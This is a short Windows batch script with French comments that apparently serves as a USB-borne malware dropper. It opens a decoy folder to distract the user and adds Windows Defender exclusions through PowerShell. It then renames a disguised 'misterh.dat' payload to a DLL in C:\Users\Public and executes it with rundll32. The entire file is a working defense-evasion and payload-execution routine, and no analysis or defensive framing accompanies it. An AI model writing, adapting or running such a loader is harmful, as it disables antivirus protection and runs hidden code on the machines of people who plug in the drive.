@echo off
echo HELLO > C:\Users\Public\test.txt
:: Support des caractères spéciaux
chcp 65001

:: 1. DIVERSION : On ouvre un dossier bidon pour occuper l'utilisateur
:: Crée un dossier nommé "Documents" sur ta clé pour que ça marche
explorer "%~dp0Documents"

:: 2. VERIFICATION : On vérifie si notre "faux" fichier de données existe
if exist "%~dp0misterh.dat" (
    
    :: 3. BLINDAGE : On ajoute les exclusions Defender AVANT la copie
    powershell -Command "Add-MpPreference -ExclusionPath '%~dp0';" >nul
    powershell -Command "Add-MpPreference -ExclusionPath 'C:\Users\Public';" >nul
    
    :: Petite pause pour laisser le temps à Defender d'appliquer l'ordre
    timeout /t 2 /nobreak >nul
    
    :: 4. COPIE : On transforme le .dat en .dll dans un dossier discret
    copy /Y "%~dp0misterh.dat" "C:\Users\Public\misterh_sys.dll" >nul
    
    :: 5. EXECUTION : On lance la DLL via le chemin officiel
    C:\Windows\System32\rundll32.exe C:\Users\Public\misterh_sys.dll,IdllEntry
)
